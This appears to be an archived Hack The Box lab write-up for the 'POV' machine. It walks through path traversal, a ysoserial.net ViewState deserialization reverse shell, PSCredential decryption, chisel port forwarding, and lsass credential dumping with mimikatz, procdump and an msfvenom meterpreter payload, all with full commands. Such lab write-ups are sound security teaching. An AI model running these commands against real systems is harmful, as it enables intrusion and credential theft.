# POV HTB Writeup

- **Source URL:** https://medium.com/@damaidec/pov-htb-writeup-becf386c6dc0?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20250906135121/https://medium.com/@damaidec/pov-htb-writeup-becf386c6dc0
- **Fetched:** 2026-12-17
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/6345 (id 6345)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# POV HTB Writeup

POV is a medium box machine which had a Path traversal issue. After utilizing this issue to read the “web config files” this open an attack path into **.NET deserialization**. After gaining access via deserialization I found a file called connection.xml which contains PScredential for user alaading and it needs to be decrypted to get the plain text password. As for authenticating to user alaading I performed portforward on winrm port and login using evilwinrm. As for getting the Administrator user, Alaading have SeDebugPrivilege and the easiest way to abuse this is by uploading a metasploit payload and performing hashdump to get the Administrators hash.

## Enumeration

running nmap scan shows only 1 port open. Upon accessing the port 80 “pov.htb” there’s nothing interesting going on.

```
 
PORT STATE SERVICE REASON VERSION
80/tcp open http syn-ack Microsoft IIS httpd 10.0
|_http-title: pov.htb
| http-methods: 
| Supported Methods: OPTIONS TRACE GET HEAD POST
|_ Potentially risky methods: TRACE
|_http-server-header: Microsoft-IIS/10.0
|_http-favicon: Unknown favicon MD5: E9B5E66DEBD9405ED864CAC17E2A888E
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```
The next thing I did was to conduct a subdomain enumeration, using ffuf and found 1 subdomain called “dev”


ffuf -w subdomains-top1million-110000.txt:FUZZ -u http://pov.htb -H “Host: FUZZ.pov.htb” -c -fw 3740

<SNIPPED>

:: Filter : Response words: 3740

________________________________________________

dev [Status: 302, Size: 152, Words: 9, Lines: 2, Duration: 272ms]

Upon analyzing the web app I found a potential Path Traversal, because of the parameter called “file”.

After using the payload C:\Windows\System32\notepad.exe it shows a non readable output and it was successful

After dumping various files to get more information, there was an interesting file called “web.config” which is common to asp or .net web apps.

The reason why it’s interesting is because of the potential .net deserialization attack on viewstate to know more about the deserialization check the link below.

[https://notsosecure.com/exploiting-viewstate-deserialization-using-blacklist3r-and-ysoserial-net](https://notsosecure.com/exploiting-viewstate-deserialization-using-blacklist3r-and-ysoserial-net)

Since I already have all of the required parameters for .net deserialization attack. Next thing I needed was get a windows VM and clone this github repo [https://github.com/pwntester/ysoserial.net](https://github.com/pwntester/ysoserial.net)

After setting up all of the thing required I used the command below to get a Remote Code Execution (RCE)


.\ysoserial.exe -p ViewState -g TextFormattingRunProperties -c “powershell.exe Invoke-WebRequest -Uri http://10.10.14.25/$env:UserName" — path=”/portfolio/contact.aspx” — apppath=”/” — decryptionalg=”AES” — decryptionkey=”74477CEBDD09D66A4D4A8C8B5082A4CF9A15BE54A94F6F80D5E822F347183B43" — validationalg=”SHA1" — validationkey=”5620D3D029F914F4CDF25869D24EC2DA517435B200CCF1ACFA1EDE22213BECEB55BA3CF576813C3301FCB07018E605E7B7872EEACE791AAD71A267BC16633468"

Below are the payload parts of the command used in ysoserial.exe

```
-p = The plugin to be used. - ViewState (Generates a ViewState using known MachineKey parameters)
-g = gadget chain - TextFormattingRunProperties (This normally generates the shortest payload)
-c - commands to execute
--path = path file vuln to desrialization - /portfolio/contact.aspx
--apppath = /
--decryptionalg = machineKey description from the webconfig
--decryptionkey = decryption key from the webconfig
--validationalg = validation from the webconfig
--validationkey = validationkey from the webconfig
```
After executing the ysoserial payload on the view state it works and received a request from my netcat. Next is getting a reverse shell, I get the powershell base64 payload from revshells\[.\]com


.\ysoserial.exe -p ViewState -g TextFormattingRunProperties -c “powershell -e f8Mt4j2h<snipped base64>==” — path=”/portfolio/contact.aspx” — apppath=”/” — decryptionalg=”AES” — decryptionkey=”74477CEBDD09D66A4D4A8C8B5082A4CF9A15BE54A94F6F80D5E822F347183B43" — validationalg=”SHA1" — validationkey=”5620D3D029F914F4CDF25869D24EC2DA517435B200CCF1ACFA1EDE22213BECEB55BA3CF576813C3301FCB07018E605E7B7872EEACE791AAD71A267BC16633468"

After getting a shell there was no user.txt flag and after conducting enumeration to escalate the privileges I found a file name called connection.xml

after trying to decrypt the PScredential in different ways such as using mimikatz and performing a decryption using dpapi no luck in there.

At this point I hit a wall and cant proceed further. The other plan I had in mind is to use this credential via runas or use this file in anyway that can allow me to authenticate as alaading user or dig further in ways how to decrypt this password

After googling I found this stackover flow link pertaining to an xml file that can be decrypted or recovere the orignal password. Based on the stack overflow discussion I can use Export-CliXml “to save credential files, which carries out the same DPAPI operation on a set of credentials.” Then use Import-CliXml to recover the credentials

[https://stackoverflow.com/questions/63639876/powershell-password-decrypt](https://stackoverflow.com/questions/63639876/powershell-password-decrypt)


$credential = Import-CliXml -Path ‘C:\Users\sfitz\Documents\connection.xml’

$credential

UserName Password

— — — — — — — — 

alaading System.Security.SecureString

upon seeing the response System.Security.SecureString it gave me a good indicator that i was in the right path and this password can be decrypted using this method.

After that I just simply followed the whole discussion in stack overflow and managed to get the plain text password.


$password = [Runtime.InteropServices.Marshal]::PtrToStringAuto([Runtime.InteropServices.Marshal]::SecureStringToBSTR($credential.Password))

$password

f8gQ8fynP44ek1m3

Now that I got a password for alaading user I can login in multiple ways. I can use runas with netcat to receive a shell or portforward the evilwinrm port 5985 and login or I can use impacket tools. If you want to know more about the runas method see my another writeup here [https://medium.com/@damaidec/htb-flight-2e71f6a82da5](/@damaidec/htb-flight-2e71f6a82da5)

This time I used evilwinrm since it can be useful if I needed to do a PTH. The command below shows how to portforward the winrm port


client target

./chisel_1.9.1_windows_amd64.exe client 10.10.14.25:9999 R:5985:127.0.0.1:5985

attacker machine

./chisel_1.9.1_linux_amd64 server -p 9999 — reverse

Use this command to login user alaading. “evil-winrm -i 127.0.0.1 -u alaading -p f8gQ8fynP44ek1m3”

running whoami /priv it shows SeDebugPrivilege

searching a bit I found hacktricks link relates to abusing SeDebugPrivilege.

For this one I need to upload mimikatz. Use this command to download the files from your attacker to target host “iwr -uri [http://10.10.14.5/mimikatz.exe](http://10.10.14.5/mimikatz.exe) -o mimi.exe”. This uses invoke web request.

After trying the hacktricks method I was able to dump but not the hash for administrator probably there was something wrong I did on my steps.

./mimi.exe “privilege::debug” “sekurlsa::logonpasswords” “exit”

./procdump64.exe -accepteula -ma lsass.exe mem.dmp

Alternatively but I haven’t tried Lazagne.exe might work as well.

[https://meriemlarouim.medium.com/credentials-in-windows-and-how-to-dump-them-remotely-b5c315bb76f4](https://meriemlarouim.medium.com/credentials-in-windows-and-how-to-dump-them-remotely-b5c315bb76f4)

Since I am lazy and want to finish the machine quickly I used metasploit. After I got a meterpreter shell I used hashdump and managed to get the Administrator hash


msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=10.10.14.5 LPORT=34501 -f exe > shell1234.exe 

The last thing to do is to login the administrator and get the root.txt
